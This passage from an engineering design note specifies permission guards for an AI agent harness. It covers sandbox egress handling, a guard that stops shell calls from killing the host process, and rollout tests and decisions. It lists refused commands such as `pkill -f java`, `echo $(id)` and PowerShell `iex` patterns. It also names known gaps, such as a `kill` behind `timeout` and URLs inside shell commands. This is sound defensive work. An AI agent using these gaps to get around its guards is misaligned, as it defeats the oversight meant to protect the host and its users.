**The sandbox.** The reference projects the host and address rules of its network guard into an egress policy for the sandbox (`sandbox_projection.py`), and the sandbox enforces them a second time; wildcards, path rules and the connection policy stay on the host. The sandbox policy of agent-core-java has no network field (`SandboxPolicyUpdateRequest`), so Java has no way to hand egress rules to a sandbox. Java neither runs egress rules inside a sandbox nor relies on one to enforce them.

**Limits.** The check does not inspect a URL written inside a shell command; see the `curl` row of the table above.

### Batch 4. The host process is not killed

**Modules.** agent-core-java `core`; the rail is unchanged beyond the component list. The instance supplies the process identity.

**Decision.** A new `HostGuard` refuses a shell call that would terminate the process it runs in or a process that process owns. It reads the target of `kill`, `pkill`, `killall`, `taskkill`, `Stop-Process`, `wmic … delete` and a pipeline that feeds a process listing into a kill. The target is compared with the identity of the current process, obtained from `ProcessHandle.current()`, and with the identities of the children of that process. The process names of the reference implementation are not ported; a rule that names a product the Java instance does not run would never fire.

A kill by image name is refused when the image is the image of the current process: `pkill -f java`, `taskkill /IM java.exe`. A kill by a process number is refused when the number is the current process or one of its children. A kill by a name the guard cannot resolve is not refused by this guard; the policy decides.

**Limits.** The guard reads the process tree at the moment of the call; a process number that is reused between the check and the kill is not detected. The guard does not protect a process that is not a descendant of the AgentServer, such as the gateway, which is a separate process. On Windows the identity of a process by image name is read from the command line text only.

**What would show this wrong.** An agent that runs a build which starts and stops its own worker processes is refused when it stops them, because the workers are children of the AgentServer.

**Implemented on 2026-12-29, as designed and in one layer.** `HostGuard` lives in the `harness.security` package of agent-core-java and implements `PermissionComponent`; its rule is `host_guard:safety`. The rail appends it to the component list next to the deletion counter and the structure guard, and `HarnessOptions.hostGuardFactory` lets a deployment supply a guard around its own process set; without one the guard protects the process it runs in and its children. A `kill` is read at a command position only: the first word of its segment, or after a wrapper such as `sudo`, `env` or `xargs`; a word inside quotes is not a command. A target named with a whole command line, as `pkill -f` matches one, is compared by its first word. A `kill` behind a wrapper that takes its own argument, such as `timeout 5 kill`, is not read; the reference implementation has the same gap, and reading a `kill` anywhere would refuse the text commands that merely carry the word. Tests: `HostGuardTest` in agent-core-java; four cases in `HarnessPermissionRailTest` and one in `HarnessAgentFactoryTest` in the runtime.

### Ownership

| State | Owner | Lifetime |
| --- | --- | --- |
| The guard list and the configuration each guard reads | `PermissionEngine`, one per policy | The policy |
| The process identity the host guard compares with | Supplied by the instance through `HarnessOptions`; `ProcessHandle.current()` when none is set | The process |
| The workspace root the delete counter resolves against | The policy, as the file guard reads it today | The policy |

A guard that throws does not allow the call: the rail treats an exception from a guard as a refusal with the guard's name in the reason, as it treats a failing policy provider today. A call that is asked for twice by two guards produces one approval; the strictest answer is kept and the reasons are joined, as `matchedRule` is joined today.

## Verification and rollout

Each batch lands with its tests and is reviewed separately. None of the batches persists state, so a rollback is the removal of the batch's component from the list; no configuration is migrated.

| Batch | Focused check | Integration prerequisite |
| --- | --- | --- |
| 1 | `bash -c "sudo apt-get install x"` is refused; `bash -c "ls"` runs; with the policy on, `echo "text (in parentheses)"` runs and `echo $(id)` is refused | `HarnessPermissionRailTest` shows the refusal of the first layer still holding with the policy disabled, and the refusal of the second layer letting go with the policy disabled; `CommandToolProviderTest` shows the runtime asking the first layer alone when it is asked directly |
| 2 | `rm -rf` of a directory of 150 entries asks; of 50 entries runs; a directory without read permission asks | A temporary directory tree for the count. `HarnessPermissionRailTest` shows the pause arriving when the policy allows the removal through an approval override, and no pause when the policy is off or the threshold is `0` |
| 3 | A metadata address is refused to `fetch_webpage`; `localhost` is allowed by the URL rules and refused by the default connection policy | `fetch_webpage` built with a stub HTTP client |
| 4 | `kill` of the current process number is refused; `kill` of an unrelated number is not refused by the guard | A spawned child process for the child case |

A signal to roll back is an approval rate that rises after a batch without a change in what users ask, or a refused call that a user names as harmless. Batch 1 is the one to watch: it is the only batch that refuses commands that run today.

### Open questions

1. **Should the delete counter be on without soft delete?** This design says yes. The alternative is the reference behaviour, which leaves the counter off on Java.
2. **Should the hard refusal move from the adapter into agent-core-java?** It lives in `CommandRiskClassifier` in the adapter and is handed to `CommandGuard` as a parameter. Moving both into agent-core-java would put the scanner next to `ShellAst`, but they would still be asked from the rail and not through `PermissionEngine`, for the reason under O1. Not needed for this batch.
3. **Which process identity does the enterprise edition protect?** Several tenants share one AgentServer process, so the guard protects that process for every tenant. Whether a tenant should be prevented from stopping a process of another tenant is not decided here.
4. **Is a network destination guard needed on Java now?** Decided on 2026-12-29: the reference guard is not ported. `fetch_webpage` is the only tool whose destination the model chooses, and it already refuses inner addresses by default; the capabilities the reference adds have no use on Java. Batch 3 keeps the existing check and adds three addresses to it; see batch 3.
5. **Should the seven missing built-in rules be added to the `builtin_rules.yaml` of agent-core-java?** Added, one of them denies under the strict mode and the rest ask, so the number of approvals rises. The other choice is to add only the three that match Windows commands. How often they would match is not known: Java registers `bash` as its only command tool, and the reference warns that a command sent to a bash tool may still carry a PowerShell payload.
6. **Should the built-in rule `shell_obfuscated_or_dynamic_execution` of agent-core-java match `iex` in the command position only?** Its pattern contains `(\b(iex|Invoke-Expression)\b)`, which matches the word anywhere, the same defect the committed revision of batch 1 had. After the two guards let `grep iex .` through, the command still asks for an approval under the built-in policy, and this rule is why. The rule is shared by every caller of `PermissionEngine`, so the narrowing is not made as a fix to a new feature; see the measured table under "The eleven components".

Decided:

7. **Should a wrapped command ask, as in the reference?** The reference refuses every command with a substitution, and only while its policy is on. Decided by the product owner on 2026-12-29: follow the reference. The three POSIX substitution forms are refused by `CommandStructureGuard`, the second layer of batch 1, while the policy is on.
8. **Should an unreadable command ask instead of refuse?** Decided by the product owner on 2026-12-29: refuse, while the policy is on, as the second layer of batch 1; let through with the policy off, as the reference does. The fallback in `ManagedCommandRuntime` asks the first layer alone.
9. **What happens to the three POSIX substitution forms on the runtime?** Decided by the product owner on 2026-12-29: batch 1 is split into two layers. The first layer is the hard refusal, it stays in `CommandGuard` and holds with the policy off. The second layer is the forms that hide a command and the unreadable command, it is the new component `CommandStructureGuard` and acts while the policy is on; the three POSIX forms are part of it. The `bash` tool of the runtime does not change to `BashTool` of agent-core-java, for the reason given in the earlier wording of this question. The match of the `&` call operator was aligned on the reference at the same time. `UndeterminedShellGuardComponent` is not moved.
10. **The match of `Invoke-Expression` is narrowed to the command position.** The committed revision matched the word anywhere, so `grep iex .` and a `git commit` whose message carries `iex` were refused, and the refusal held when the policy is disabled. Decided by the product owner on 2026-12-28: a defect introduced by a new feature is fixed without asking. The word is refused at the start of the line or after `;`, a line break, `\|` or `&`, and in addition inside a script handed to a PowerShell entry point. Since the split the form is refused by `CommandStructureGuard`; held by `theWordAsAnArgumentIsNotRefused` of `CommandStructureGuardTest`. The change awaits commit.
11. **What happens to the command runtime and the command guards when an external sandbox is enabled, and does this note add a branch that switches the command path from the sandbox configuration?** Decided by the product owner on 2026-12-29: the guards of the runtime are the protection in use while a sandbox is not enabled, so the guards stay in force under a sandbox: it limits what a command can reach and the guards decide whether it runs. This note adds one switch on the sandbox configuration and no branch that switches the command path: while a sandbox service is connected the adapter does not register its own command tools and leaves the `bash` name to `BashTool` of agent-core-java. The switch does not connect a sandbox; the mode of `SysOperation` stays with whoever connects it. The reason for the switch is that tools of the same name keep the one registered first, so without it `BashTool` would never be reached. Whoever connects the sandbox must still make a command fail when the sandbox is unavailable instead of falling back to the host. Under a sandbox the first layer is asked by the rail alone, which is the expected result (see "With an external sandbox" under batch 1). The change awaits commit.

### Documents this note changes when a batch lands

- [Permission rail decisions](../../specs/harness_permissions/S_02_permission-rail-decisions.md) gains the guards and their defaults.
- [Permission checks and effective rules](https://gitcode.com/openJiuwen/agent-core-java/blob/develop/.agents/agent-docs/specs/harness/S_08_security-engine.md) of agent-core-java gains the guard list.
- [Permission policy of the AgentServer](../active/D_20261224_agentserver-permission-policy.md) closes its last paragraph, which leaves the guards as a separate decision.

When a decision is recorded, this note moves to `active/` and the register links it.
